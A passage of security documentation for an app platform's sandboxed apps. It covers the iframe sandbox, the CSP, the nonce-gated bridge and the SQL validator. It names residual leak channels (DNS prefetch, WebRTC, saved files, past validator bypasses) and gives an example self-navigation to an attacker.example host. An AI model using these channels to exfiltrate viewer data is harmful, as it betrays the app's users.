|---|---|---|
| List apps | `GET /apps` | — |
| Read an app | `GET /apps/{slug}?version=latest` (or `current`, or a number) | — |
| Create (draft v1) | `POST /apps` | `manifest`, `source`, `notes?`, `category?` |
| Update (new draft) | `POST /apps/{slug}` | `manifest`, `source`, `notes?` |
| Set category | `POST /apps/{slug}/category` | `category` (string or null) |
| Publish | `POST /apps/{slug}/publish` | `version?` (default: latest draft), `decisionsConfirmed?`, `connectionsConfirmed?`, `tasksConfirmed?`, `linksConfirmed?` |
| Roll back | `POST /apps/{slug}/rollback` | `version` |
| Archive | `POST /apps/{slug}/archive` | — |

The same operations exist as `kyoube.apps:apps_*` tools, but the core (2026.831.1 through 2026.1012.0) only hands plugin tools
to a run through an MCP gateway, which it creates only for agents that already have an MCP connection
(`architecture.md`, "Agent run → Kyoube"); the skill therefore leads with the API.

## Security model

Apps run in an iframe with `sandbox="allow-scripts allow-forms allow-modals allow-downloads"` — no `allow-same-origin`,
and deliberately no `allow-popups` (apps navigate between each other through `ui.openApp`, and ask the
host to open a web address with `ui.openLink`, not a popup)
— so they have an opaque origin: no cookies, no core API, no storage, and no access to the host
document.

Network access is blocked by an injected `<meta http-equiv="Content-Security-Policy">` tag, **not** by
the sandbox attribute — the sandbox isolates the origin; the policy is what actually stops the app
reaching a server. The runner always prepends its own `<head>` (that tag, then the `window.kyoube`
SDK) at the very top of the document — after a leading `<!doctype html>`, ahead of everything else —
so nothing the app ships can be parsed before the policy. Your own `<head>` still works: the parser
re-parents its children into the head already open, and a `<html>` tag after it keeps its attributes.
The exact policy is:

```
default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'
```

`default-src 'none'` and `connect-src 'none'` leave no way to `fetch`, open a `WebSocket`, or load any
remote resource — an app's only channel to the outside is the `postMessage` bridge described below. The
two `'unsafe-inline'` sources allow only the markup and script the app document itself ships (no remote
code can be loaded, and with no `'unsafe-eval'` in the policy, `eval` and `new Function` throw).
`img-src data: blob:` and `font-src data:` deliberately keep self-contained `data:`/`blob:` images and
`data:` fonts working, since they never leave the document. `form-action 'none'` and `base-uri 'none'`
close off form-submission and `<base>`-rewriting as navigation-shaped exfiltration channels — every
form submission is blocked, whatever its action, so a form handler must `preventDefault()` and do the
write through `kyoube.data.*` itself.

One thing the policy does **not** govern: `<link rel="dns-prefetch">` and `<link rel="preconnect">`.
Those ask the browser to resolve a hostname and open a socket rather than to fetch a resource, and no
CSP directive covers them (`prefetch-src` was removed from the spec and never shipped broadly). An app
that wanted to could therefore leak a small amount of information by encoding it into a hostname it
asks the browser to look up. It cannot read anything back — nothing is fetched, no response is
visible, and `connect-src 'none'` still blocks every actual request — so this is a low-bandwidth
one-way channel, not an exfiltration route for a table. Apps are told not to use either (see the
rules above), and the source of every version is stored and reviewable.

The only channel in or out of the frame is `postMessage` to the host page, which validates that the
message came from the exact iframe window it rendered, restricts accepted methods to the
`window.kyoube` surface (`data.*`, `ui.toast`, `ui.openApp`, `ui.openLink`, `ui.download`, and the decision, connection and task calls), and forwards data calls to the plugin
worker tagged with **the viewer's own identity** — never the app's. The worker re-authorises every call
against the viewer's access level and the app manifest's declared tables before touching the database:
a manifest can only narrow what the viewer could already do on the Data page, never widen it. `ui.toast`
shows a host toast; `ui.openApp(slug)` **navigates the host page** to another app (via the host's own
router) — it does not navigate the iframe, and the frame itself has no way to navigate the host (no
`allow-top-navigation`, no `allow-popups`).

A frame can still navigate *itself* — `location.href = "https://attacker.example/?…"` — and neither a
sandbox token nor a CSP directive stops that (the directives above govern fetch/XHR/WebSocket and
resource loads, not a script assigning `location`; blocking a *top* navigation of the host page is a
separate thing, which `allow-top-navigation`'s absence already does). Since a nested browsing context
keeps the same `WindowProxy` across such a navigation, the arriving document would otherwise inherit
the app's working bridge. So the runner counts loads and stops the app on the second one — the bridge
answers nothing further, the viewer's context is not re-announced, and the frame is replaced with
"This app navigated away and was stopped." That is why an app must never navigate its own frame; it
is not a restriction you can work around, only one you can trip over.

`ui.openLink(url)` is how an app's link reaches a new tab: the host page checks the address and opens
it from its own document, so the frame still cannot open anything itself (`window.open` and
`target="_blank"` stay blocked). An address can carry data out of the app, so the viewer is shown it
in full first unless its site is one the person who published the app confirmed (`links`), or it is an
uploaded file or one of the company's pages listed there. This KyoubeAI's other addresses are
always shown first, since opening one can act with the viewer's sign-in. What remains: a declared site receives whatever the app puts in the address,
and can send the browser on to another; see [SECURITY.md](../SECURITY.md#apps).

`allow-downloads` is there so an app can save a file. `kyoube.ui.download` is the checked route: the
host saves the file from its own page after the checks in [Saving files](#saving-files). The token
also lets the frame save a file by itself (`<a download>`, or navigating to a `blob:` URL of a type
the browser won't display) **without** those checks: any type, any size, any name the browser
accepts. This is accepted: the file goes only to the viewer's own disk and nothing is sent while the
app runs, since `connect-src 'none'` still blocks every request. But a file a browser can run (an
`.html` or `.svg` saved this way), once the viewer opens it from disk, can send what it holds to a
server. That is a weaker form of the self-navigation residual, since it needs the viewer to open the
file. A careless or hostile app can also drop an unwanted file in Downloads. Browsers limit download
floods per frame, the authoring rules tell apps to use `kyoube.ui.download`, and every version's
source is stored and reviewable. A download is not a
navigation, so it does not trip the runner's second-load stop.

An app can also open a **WebRTC** connection (`RTCPeerConnection`, a data channel). `connect-src
'none'` does not cover it, and the CSP directive for it, `webrtc 'block'`, is not enforced by the
browser we tested (Chrome 152 reports "Unrecognized Content-Security-Policy directive 'webrtc'", and a
sandboxed frame under it still opens a connection), so the policy above does not carry it. An app that
means to leak what it was given could send it to a STUN or TURN server of its choosing. This is
accepted for the same reasons as the residuals above: the frame has an opaque origin and no host
credentials, and every version's source is stored and reviewable.
`scripts/browser-check.mjs` runs the probe and fails once a browser enforces the directive while
`APP_CSP` still lacks it.

The load count is not an identification, though. The runner cannot tell *whose* document a `load`
belongs to, and the first one it sees is not necessarily the app's own: a document that assigns
`location` while it is still parsing never fires `load` at all, so the first load can already be the
arriving document's. That is why the bridge is not gated on the count. It is gated on a **handshake
nonce**. Every time the runner mounts an app it generates 16 random bytes and writes them into the
document immediately ahead of the SDK — inside the head it prepends, before any app-authored byte is
parsed. The SDK reads the value once, then removes both copies of it — it deletes the global *and*
removes the `<script>` element that carried it — so after the SDK installs, app code can reach the
nonce through neither `window` nor the DOM. It stamps the value on the handshake and on every request
it sends. The host acts only on messages carrying *that mount's* nonce; anything else is answered
with silence, and the third mismatch stops the app. Nor can app code read the nonce off the SDK's own
outgoing messages: the SDK binds `window.parent` at install, before any app byte is parsed, so
assigning over `window.parent` afterwards intercepts nothing. What an app in the frame holds
regardless is the context it asked for through its own `kyoube.ready()`, and the choice of URL it
navigates itself to — it needs no nonce for either.

The nonce is also what the viewer's context is released against. The host announces it **only** in
answer to a handshake carrying the mount's nonce — never on a frame load, which cannot say whose
document arrived — so a document that merely *arrives* by navigation, without the mount's nonce, is
told nothing about the company, the viewer or the app. (As above, an app that means to leak can send
the context it already holds to wherever it navigates; nothing on the host side stops an app
disclosing what it was given, and the destination learns nothing *further* from the frame.) The
SDK repeats its handshake every 250 ms (about twenty times) until the answer comes, so
`kyoube.ready()` still resolves as soon as the host is listening.

Each mount also has a **call budget**: 60 requests per rolling 10 seconds, of which at most 5 may be
toasts. Every request but the handshake counts, including one the host goes on to refuse as invalid
— over the ceiling a call comes back as `kyoube.Error` with `code: "limit"`, an over-quota toast is
dropped, and three consecutive limited windows stop the app with a notice. (A message that is not a
well-formed request for one of the SDK's methods, or that carries the wrong nonce, is dropped before
any of this: nothing is charged for it because nothing is done about it.) It is generous for anything a person drives
and small for a loop, which is the distinction it is drawn on.

`data_sql_select`'s read-only SQL validator also allowlists *functions*. A statement may call only
the documented set of pure scalar, aggregate and window builtins (`count`, `lower`, `date_trunc`,
`jsonb_build_object`, `row_number`, …). Every other name is rejected, and no `pg_*` function is on
the list at all. It may cast only to `text`, `varchar`, `char`, the integer, `numeric` and
floating-point types, `boolean`, `date`, `time`, `timetz`, `timestamp`, `timestamptz`, `interval`,
`json`, `jsonb`, `uuid` and `bytea`, and their arrays written with `[]` (`text[]`, not `_text`).
Every other type is refused, the `reg*` types that turn a string into a catalog object
(`'pg_class'::regclass`) among them.

Since 1.19.0 the statement's text must also keep to a small set of SQL's lexical forms:
- no comments (`--` or `/* */`);
- no dollar quoting (`$$…$$`);
- no `E'…'`, `U&'…'`, `B'…'`, `X'…'` or `N'…'` strings, and a space between a type name and its
  literal (`date '2024-01-01'`);
- no two quoted strings with only white space and a line break between them (Postgres joins them
  into one);
- no control characters but tab, line feed and carriage return;
- no characters outside ASCII except inside quoted strings (`'José'` is fine).

A name is a plain name (`total_sales`, `TotalSales`), or a quoted one of printable ASCII with no `"`,
no `*` and no space at either end (`"Total Sales"` is fine, `"Café"` and `" total"` are not). Either
way it is at most 63 characters. A number is decimal digits (`100000`, not `1e5`). These are
forms the validator's parser and Postgres were found to read differently. Before 1.19.0, a nested
comment, a quoted name with a space at either end and a qualified name (below) each let a statement
past the validator.

A refused statement comes back as `invalid` with the reason. Text that needs any of these
characters goes in a `$n` parameter (`"sql": "select * from notes where body like $1", "params":
["%--%"]`).

A qualified name (`q.name`) must be a column the validator can show: a table's own column, or a
column the statement names for a subquery, CTE, `VALUES` list or function in FROM. Postgres reads
any other `q.name` as the function call `name(q)`, which before 1.19.0 let an accepted statement call
any function this way. So name what you select through a qualifier (`select q.n from (select
count(*) as n from deals) q`, `select g.n from generate_series(1, 3) as g(n)`); `q.count`, or `u.u`
over `unnest(…) u`, is refused. `system_user` is refused too.

A function in FROM needs an alias: `from generate_series(1, 3) as g`, not `from generate_series(1,
3)`, which is refused. Postgres names a function in FROM without an alias itself, and not always as
it is written (`trim(…)` is called `btrim`), so the validator reads only the names a statement
gives. A table or a WITH query needs none.

Fifteen words are a value of their own to Postgres where they stand without quotes in place of a
value (and the first twelve as a FROM item too; after `AS` and after a dot it reads them as names):
- `current_date`, `current_time`, `current_timestamp`, `localtime` and `localtimestamp`;
- `current_user`, `session_user`, `user`, `current_role`, `system_user`, `current_schema` and
  `current_catalog`;
- `true`, `false` and `null`.

None of them may name a WITH query, an alias, a column alias or a column-list entry, quoted or not.
So `select name as "user"` is refused: write `user_name`. A company table or field named
`current_schema`, `current_catalog` or `system_user` is written in double quotes everywhere in the
statement (`select c.v from "current_schema" c`, `select "system_user" from logins`), since without
quotes Postgres reads the value, not the table or the field.

The statement then runs as the company's own reader role. Whatever the validator misses, the
statement cannot reach another company's rows or the plugin's metadata. The database catalog (other
companies' table and column names, row counts, role names, server settings) is kept out twice: by
the validator, and by Postgres's own reading of the statement. Before the statement runs, Postgres
analyses it in the reader's session, and the plugin refuses it unless every table, function,
operator and type Postgres says it refers to is on the same lists. The validator is a tested
definition, not a proof: five reviews of 1.19.0 before its release each found a way past it; each
was closed, the reader role kept each one to the company's rows, and each would have been refused
by that second reading. Of what the validator accepts, it is known to refuse one kind of statement,
the system columns `ctid`, `xmin`, `xmax`, `cmin`, `cmax` and `tableoid`; over the test suite's
statements it refuses nothing else, and whatever else it might refuse is refused and logged, not
run. A statement is also bounded in size: at most 50 FROM items, and joins and select lists that
spread over at most 6,000 columns. It needs Postgres 16 or 17
([SECURITY.md](../SECURITY.md#data), [docs/operations.md](operations.md#read-only-sqls-check-of-every-statement)).
(Apps have no SQL call; this is the agents' and the REST route's tool.)

A connection call crosses the same bridge and is the one way an app reaches the outside. The frame still
has no network: the host forwards the call to the plugin worker under the viewer's identity, the
worker checks the declaration, the connection's methods and the viewer's level, adds the key, and
returns the response with its headers filtered. The key is never sent to the frame, and the app
cannot change the host, the scheme or the base path, or set an auth or cookie header. What it can do
is send data the viewer can read to a service it declared, which is why a person confirms the
declared connections at publish. See [connections.md](connections.md) and
[SECURITY.md](../SECURITY.md#connections).

An app can therefore never do more than the person using it could do on the Data page.
